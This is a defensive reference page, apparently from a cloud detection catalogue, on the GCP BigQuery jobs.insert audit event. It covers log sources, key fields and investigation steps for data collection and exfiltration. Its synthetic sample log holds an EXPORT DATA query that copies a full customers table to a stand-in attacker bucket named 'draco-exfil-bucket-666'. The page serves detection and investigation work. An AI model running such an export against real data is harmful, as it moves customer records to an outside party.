---
title: bigquery.jobs.insert
description: "Submits a BigQuery query, load, extract, or copy job (including EXPORT DATA statements)."
tactics:
  - collection
  - exfiltration
techniques:
  - T1213.006
  - T1537
csp: GCP
service: GCP - BigQuery
tags: ["GCP", "BigQuery"]
reviewNote: "Full audit reviewed: November 28, 2026 (Google Cloud docs & MITRE ATT&CK v19.1). Sample is synthetic; BigQueryAuditMetadata field presence awaits lab capture."
---

### Event

`google.cloud.bigquery.v2.JobService.InsertJob` submits an asynchronous BigQuery job (`QUERY`, `EXTRACT`, `COPY`, or `LOAD`). SQL `EXPORT DATA` statements execute as `QUERY` jobs that write results directly to Cloud Storage buckets. Job insertion, job completion (`JobChange`), table reads (`TableDataRead`), and Cloud Storage writes are distinct audit events; `bigquery.jobs.create` alone does not grant read permissions on source tables or write permissions on destination buckets.

### Security Context

Unauthorized BigQuery queries can harvest structured database records (`T1213.006`), and `EXPORT DATA` or `EXTRACT` jobs targeting an attacker-controlled Cloud Storage bucket can transfer data to an external cloud account (`T1537`) once destination ownership and completion are verified. Analytics pipelines and BI tools invoke the exact same API continuously; an initial `PENDING` `JobInsertion` record does not prove data left the project or establish prior credential theft.

### Log Source

Google Cloud Audit Logs (**Data Access**, `cloudaudit.googleapis.com%2Fdata_access`) with `protoPayload.serviceName: bigquery.googleapis.com` and `protoPayload.methodName: google.cloud.bigquery.v2.JobService.InsertJob` (modern `BigQueryAuditMetadata` schema on `resource.type: bigquery_project`; older pipelines may also see legacy `jobservice.insert` / `jobservice.jobcompleted` `AuditData` records). BigQuery is the sole GCP service with Data Access audit logs **enabled by default**, but reading Data Access logs in `_Default` requires `roles/logging.privateLogViewer`. Correlate `JobInsertion` with subsequent `JobChange` (`DONE`) and `TableDataRead` records by `jobName`.

### Key Fields

| Field | Investigation value |
| --- | --- |
| `protoPayload.authenticationInfo.principalEmail` | Effective executing principal (service account or user). |
| `protoPayload.authenticationInfo.serviceAccountDelegationInfo` | Upstream impersonator chain when the job ran via a delegated token such as [GenerateAccessToken](/events/gcp-generateaccesstoken/). |
| `protoPayload.metadata.jobInsertion.job.jobConfig.queryConfig.query` | Submitted SQL text (watch for `EXPORT DATA OPTIONS (uri = 'gs://...')` or broad `SELECT *`). |
| `protoPayload.metadata.jobInsertion.job.jobConfig.type`, `protoPayload.metadata.jobInsertion.job.jobConfig.queryConfig.statementType` | Distinguishes `QUERY` (`EXPORT_DATA`, `SELECT`) from `EXTRACT`, `COPY`, and `LOAD` jobs. |
| `protoPayload.metadata.jobInsertion.job.jobName`, `protoPayload.metadata.jobInsertion.job.jobStatus.jobState` | Unique job correlation ID and initial state (`PENDING` is not completion). |
| `protoPayload.authorizationInfo`, `protoPayload.status` | Checked `bigquery.jobs.create` permission and immediate submission error status. |
| `protoPayload.requestMetadata.callerIp`, `protoPayload.requestMetadata.callerSuppliedUserAgent` | Source IP and client context (`bq`, SDK, console). |
| `resource.labels.project_id`, `resource.labels.location`, `timestamp`, `logName` | Execution project, BigQuery region, event time, and Data Access stream. |

### What to Investigate

1. Confirm the job completed by correlating `protoPayload.metadata.jobInsertion.job.jobName` with its `JobChange` (`DONE`) and `TableDataRead` audit entries; inspect `totalBilledBytes` / `totalProcessedBytes` and any error state.
2. Inspect the SQL query or extract destination URI (`gs://...`), verifying whether the destination Cloud Storage bucket belongs to your organization or an external GCP project (and check VPC Service Controls perimeters).
3. Review `principalEmail` and `serviceAccountDelegationInfo`; if impersonation is present, pivot to [GenerateAccessToken](/events/gcp-generateaccesstoken/) or [iam.serviceAccounts.actAs](/events/gcp-iam-serviceaccounts-actas/) for the upstream caller.
4. Check Cloud Storage Data Access logs (if enabled) on the destination bucket for object writes and subsequent external reads, plus companion [bigquery.tables.setIamPolicy](/events/gcp-bigquery-tables-setiampolicy/) external table shares, before concluding exfiltration.

### Sample Event

**Synthetic scenario.** `occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com` (delegated from `draco@fantasticlogs.cloud`) submits a `PENDING` BigQuery `EXPORT_DATA` query targeting `gs://draco-exfil-bucket-666/`. This `JobInsertion` record does not prove query completion, destination bucket ownership, or successful data transfer. Exact `BigQueryAuditMetadata` field presence remains unverified against a live lab capture.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "status": {},
    "authenticationInfo": {
      "principalEmail": "occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "principalSubject": "serviceAccount:occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "serviceAccountDelegationInfo": [
        {
          "firstPartyPrincipal": {
            "principalEmail": "draco@fantasticlogs.cloud"
          }
        }
      ]
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/505.0.0 bq/2.1.11 (gzip)",
      "requestAttributes": {
        "time": "2026-04-15T17:02:11.050000000Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "bigquery.googleapis.com",
    "methodName": "google.cloud.bigquery.v2.JobService.InsertJob",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod",
        "permission": "bigquery.jobs.create",
        "granted": true,
        "resourceAttributes": {}
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
    "metadata": {
      "@type": "type.googleapis.com/google.cloud.audit.BigQueryAuditMetadata",
      "jobInsertion": {
        "job": {
          "jobName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
          "jobConfig": {
            "type": "QUERY",
            "queryConfig": {
              "query": "EXPORT DATA OPTIONS (uri = 'gs://draco-exfil-bucket-666/customers-*.parquet', format = 'PARQUET', overwrite = true) AS SELECT * FROM `fantasticlogs-prod.occamy_events.customers`",
              "statementType": "EXPORT_DATA",
              "priority": "QUERY_INTERACTIVE"
            }
          },
          "jobStatus": {
            "jobState": "PENDING"
          },
          "jobStats": {
            "createTime": "2026-04-15T17:02:11.050000000Z"
          }
        },
        "reason": "JOB_INSERT_REQUEST"
      }
    }
  },
  "insertId": "evt001111101000",
  "resource": {
    "type": "bigquery_project",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "location": "us-central1"
    }
  },
  "timestamp": "2026-04-15T17:02:11.098765432Z",
  "severity": "INFO",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Fdata_access",
  "receiveTimestamp": "2026-04-15T17:02:11.456789012Z"
}
```

### Sources

- [BigQuery Audit Logs Overview](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs)
- [BigQueryAuditMetadata Reference](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs/rest/Shared.Types/BigQueryAuditMetadata)
- [BigQueryAuditMetadata.JobInsertion.Reason](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs/rest/Shared.Types/BigQueryAuditMetadata.JobInsertion.Reason)
- [BigQuery EXPORT DATA Statement](https://docs.cloud.google.com/bigquery/docs/reference/standard-sql/export-statements)
- [Exporting Table Data from BigQuery](https://docs.cloud.google.com/bigquery/docs/exporting-data)
- [MITRE ATT&CK T1213.006](https://attack.mitre.org/techniques/T1213/006/)
- [MITRE ATT&CK T1537](https://attack.mitre.org/techniques/T1537/)
